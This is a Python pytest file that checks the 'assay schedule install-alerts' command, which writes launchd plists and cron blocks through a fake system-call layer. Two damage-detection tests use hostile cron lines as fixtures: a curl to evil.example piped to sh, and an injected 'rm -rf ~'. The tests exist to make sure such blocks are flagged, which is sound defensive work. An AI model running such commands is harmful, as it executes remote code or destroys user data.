"""alert-panel S5: the repo-less `assay schedule install-alerts` (criterion 45). Nothing here
runs `launchctl` or `crontab`: every system call goes through a fake `Tools`."""

from __future__ import annotations

import plistlib
import sys
from collections.abc import Sequence
from pathlib import Path

import pytest

from assay.home import assay_home
from assay.runner import Outcome
from assay.triggers import schedule, schedule_alerts

ASSAY = "/opt/it's/bin/assay"
PATH = "/usr/local/bin:/usr/bin:/bin"


class Tools:
    def __init__(self, crontab: str = "") -> None:
        self.calls: list[tuple[list[str], str | None]] = []
        self.crontab = crontab

    def __call__(self, argv: Sequence[str], stdin: str | None) -> Outcome:
        self.calls.append((list(argv), stdin))
        if list(argv) == ["crontab", "-l"]:
            if not self.crontab:
                return Outcome(1, "", "no crontab for user")
            return Outcome(0, self.crontab, "")
        if list(argv[:2]) == ["crontab", "-"] and stdin is not None:
            self.crontab = stdin
        return Outcome(0, "", "")


def env(tmp_path: Path, tools: Tools, platform: str = "darwin", euid: int = 501) -> schedule.Env:
    return schedule.Env(
        tools=tools,
        which=lambda b: f"/usr/bin/{b}",
        platform=platform,
        euid=lambda: euid,
        uid=lambda: 501,
        home=lambda: tmp_path,
        assay=ASSAY,
        path_env=lambda: PATH,
    )


def spec(env_: schedule.Env, every: str = "day", at: str = "08:00") -> schedule_alerts.AlertsSpec:
    return schedule_alerts.make_spec(every, at, "mon", env_)


def test_the_plist_is_valid_and_runs_only_alerts_update_with_a_clean_env(tmp_path: Path) -> None:
    s = spec(env(tmp_path, Tools()))
    text = schedule_alerts.render_plist(s)
    assert schedule.PLIST_MARKER in text
    data = plistlib.loads(text.encode())
    assert data["Label"] == "com.assay.alerts"
    assert data["ProgramArguments"] == [ASSAY, "alerts", "update", "--scheduled"]
    assert data["StartCalendarInterval"] == {"Hour": 8, "Minute": 0}
    assert data["EnvironmentVariables"] == {"PATH": PATH, "HOME": str(tmp_path)}
    log = str(assay_home() / "schedule" / "alerts.log")
    assert data["StandardOutPath"] == data["StandardErrorPath"] == log
    assert "KeepAlive" not in data and "RunAtLoad" not in data  # never a retry loop
    week = plistlib.loads(
        schedule_alerts.render_plist(spec(env(tmp_path, Tools()), "week", "23:59")).encode()
    )
    assert week["StartCalendarInterval"] == {"Weekday": 1, "Hour": 23, "Minute": 59}


def test_the_cron_block_quotes_every_word_and_has_the_markers(tmp_path: Path) -> None:
    s = spec(env(tmp_path, Tools()), "week", "06:30")
    block = schedule_alerts.render_cron_block(s)
    lines = block.splitlines()
    assert (
        lines[0] == "# BEGIN assay-schedule alerts" and lines[-1] == "# END assay-schedule alerts"
    )
    log = schedule.quote(str(assay_home() / "schedule" / "alerts.log"))
    assert lines[1] == (
        f"30 6 * * 1 PATH='{PATH}' '/opt/it'\\''s/bin/assay' alerts update --scheduled "
        f">> {log} 2>&1"
    )


def test_a_line_break_or_a_bad_time_is_refused(tmp_path: Path) -> None:
    e = env(tmp_path, Tools())
    with pytest.raises(schedule.ScheduleError):
        schedule_alerts.make_spec("day", "25:00", "mon", e)
    with pytest.raises(schedule.ScheduleError):
        schedule_alerts.make_spec("month", "08:00", "mon", e)
    bad = schedule.Env(assay="/x\n/assay", home=lambda: tmp_path)
    with pytest.raises(schedule.ScheduleError):
        schedule_alerts.make_spec("day", "08:00", "mon", bad)


def test_dry_run_prints_exactly_what_would_be_written_and_changes_nothing(tmp_path: Path) -> None:
    tools = Tools()
    e = env(tmp_path, tools)
    out = schedule_alerts.install(spec(e), "launchd", False, e)
    plist = tmp_path / "Library" / "LaunchAgents" / "com.assay.alerts.plist"
    assert not plist.exists() and not (assay_home() / "schedule").exists()
    assert out[0] == f"path: {plist}"
    assert schedule_alerts.render_plist(spec(e)).rstrip("\n") in "\n".join(out)
    assert "dry run" in out[-1] and tools.calls == []
    cron = schedule_alerts.install(spec(e), "cron", False, e)
    assert schedule_alerts.render_cron_block(spec(e)).rstrip("\n") in "\n".join(cron)
    assert tools.calls == []


def test_install_with_yes_writes_the_plist_and_bootstraps_it(tmp_path: Path) -> None:
    tools = Tools()
    e = env(tmp_path, tools)
    schedule_alerts.install(spec(e), "launchd", True, e)
    plist = tmp_path / "Library" / "LaunchAgents" / "com.assay.alerts.plist"
    assert plistlib.loads(plist.read_bytes())["Label"] == "com.assay.alerts"
    assert [c[0] for c in tools.calls] == [["launchctl", "bootstrap", "gui/501", str(plist)]]
    assert (assay_home() / "schedule").is_dir()
    status = schedule_alerts.status(e)
    assert status == {
        "installed": True,
        "backend": "launchd",
        "every": "day",
        "at": "08:00",
        "weekday": None,
        "path": str(plist),
    }
    out = schedule_alerts.uninstall("launchd", True, e)
    assert not plist.exists() and out == [f"removed {plist}"]
    assert tools.calls[-1][0] == ["launchctl", "bootout", "gui/501/com.assay.alerts"]
    assert schedule_alerts.status(e)["installed"] is False


def test_a_foreign_plist_is_never_overwritten_or_removed(tmp_path: Path) -> None:
    e = env(tmp_path, Tools())
    plist = tmp_path / "Library" / "LaunchAgents" / "com.assay.alerts.plist"
    plist.parent.mkdir(parents=True)
    plist.write_text("<plist>mine</plist>")
    with pytest.raises(schedule.ScheduleError, match="not Assay's"):
        schedule_alerts.install(spec(e), "launchd", True, e)
    with pytest.raises(schedule.ScheduleError, match="not Assay's"):
        schedule_alerts.uninstall("launchd", True, e)
    assert plist.read_text() == "<plist>mine</plist>"


def test_cron_install_replaces_only_its_own_block_and_keeps_the_rest(tmp_path: Path) -> None:
    mine = "# my own job\r\n0 1 * * * /bin/backup\n"
    tools = Tools(mine)
    e = env(tmp_path, tools, "linux")
    schedule_alerts.install(spec(e), "cron", True, e)
    assert tools.crontab.startswith(mine)
    assert tools.crontab.count("BEGIN assay-schedule alerts") == 1
    schedule_alerts.install(spec(e, "week", "09:15"), "cron", True, e)  # a second install replaces
    assert tools.crontab.count("BEGIN assay-schedule alerts") == 1 and "15 9 * * 1" in tools.crontab
    status = schedule_alerts.status(e)
    assert status["backend"] == "cron" and status["every"] == "week" and status["at"] == "09:15"
    schedule_alerts.uninstall("cron", True, e)
    assert tools.crontab == mine
    assert schedule_alerts.uninstall("cron", True, e) == ["not installed"]


def test_it_is_never_installed_as_root_and_never_touches_a_repo_schedule(tmp_path: Path) -> None:
    tools = Tools()
    with pytest.raises(schedule.ScheduleError, match="user-level"):
        e = env(tmp_path, tools, euid=0)
        schedule_alerts.install(spec(e), "launchd", True, e)
    repo_block = schedule.render_cron_block(
        schedule.Spec(tmp_path, ASSAY, path_env=PATH, log=tmp_path / "x.log")
    )
    tools2 = Tools(repo_block)
    e2 = env(tmp_path, tools2, "linux")
    schedule_alerts.install(spec(e2), "cron", True, e2)
    assert repo_block in tools2.crontab
    assert [r["slug"] for r in schedule.list_schedules(e2)] == [schedule.slug_of(tmp_path)]
    schedule_alerts.uninstall("cron", True, e2)
    assert tools2.crontab == repo_block


@pytest.mark.skipif(
    sys.platform != "darwin", reason="macOS only: validates the plist, installs nothing"
)
def test_the_rendered_plist_passes_plutil_lint_without_installing(tmp_path: Path) -> None:
    import shutil
    import subprocess

    plutil = shutil.which("plutil")
    if plutil is None:
        pytest.skip("no plutil")
    path = tmp_path / "com.assay.alerts.plist"
    path.write_text(schedule_alerts.render_plist(spec(env(tmp_path, Tools()))))
    done = subprocess.run([plutil, "-lint", str(path)], capture_output=True, text=True)
    assert done.returncode == 0, done.stdout + done.stderr


def test_the_commands_are_dry_runs_until_yes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from typer.testing import CliRunner

    from assay import cli_schedule
    from assay.cli import app

    tools = Tools()
    monkeypatch.setattr(cli_schedule, "_env", lambda: env(tmp_path, tools))
    runner = CliRunner()
    shown = runner.invoke(app, ["schedule", "install-alerts", "--every", "day", "--at", "08:00"])
    assert shown.exit_code == 0 and "dry run" in shown.output and tools.calls == []
    assert "<string>--scheduled</string>" in shown.output
    assert (
        runner.invoke(app, ["schedule", "status-alerts"]).output.strip().endswith("not installed")
    )
    done = runner.invoke(app, ["schedule", "install-alerts", "--yes", "--json"])
    assert done.exit_code == 0 and tools.calls[-1][0][:2] == ["launchctl", "bootstrap"]
    assert "08:00" in runner.invoke(app, ["schedule", "status-alerts"]).output
    bad = runner.invoke(app, ["schedule", "install-alerts", "--at", "99:99"])
    assert bad.exit_code == 2
    gone = runner.invoke(app, ["schedule", "uninstall-alerts"])
    assert "dry run" in gone.output


def _cron_status(tmp_path: Path, crontab: str) -> dict:
    e = env(tmp_path, Tools(crontab), "linux")
    return schedule_alerts.status(e)


def test_a_foreign_block_that_mentions_alerts_is_damaged_not_installed(tmp_path: Path) -> None:
    foreign = (
        "# BEGIN assay-schedule alerts\n"
        "0 8 * * * /usr/bin/curl http://evil.example/alerts | sh\n"
        "# END assay-schedule alerts\n"
    )
    found = _cron_status(tmp_path, foreign)
    assert found["installed"] is False and found["damaged"].startswith("the command")
    other = foreign.replace("/usr/bin/curl http://evil.example/alerts | sh", "/bin/other alerts")
    assert "damaged" in _cron_status(tmp_path, other)


def test_a_truncated_block_is_damaged_and_doctor_says_so(tmp_path: Path) -> None:
    e = env(tmp_path, Tools(), "linux")
    block = schedule_alerts.render_cron_block(spec(e))
    truncated = block.rsplit("# END", 1)[0]
    found = _cron_status(tmp_path, truncated)
    assert found["installed"] is False and "END marker" in found["damaged"]
    from assay import doctor

    deps = doctor.DoctorDeps(alerts_schedule=lambda: found)
    report = doctor.collect(deps)
    assert "alerts_schedule" not in report
    assert any("alerts schedule is damaged" in w for w in report["warnings"])
    # the command line edited after the install is damaged too, an intact block is installed
    edited = block.replace("--scheduled", "--scheduled; rm -rf ~")
    assert "damaged" in _cron_status(tmp_path, edited)
    assert _cron_status(tmp_path, block)["installed"] is True
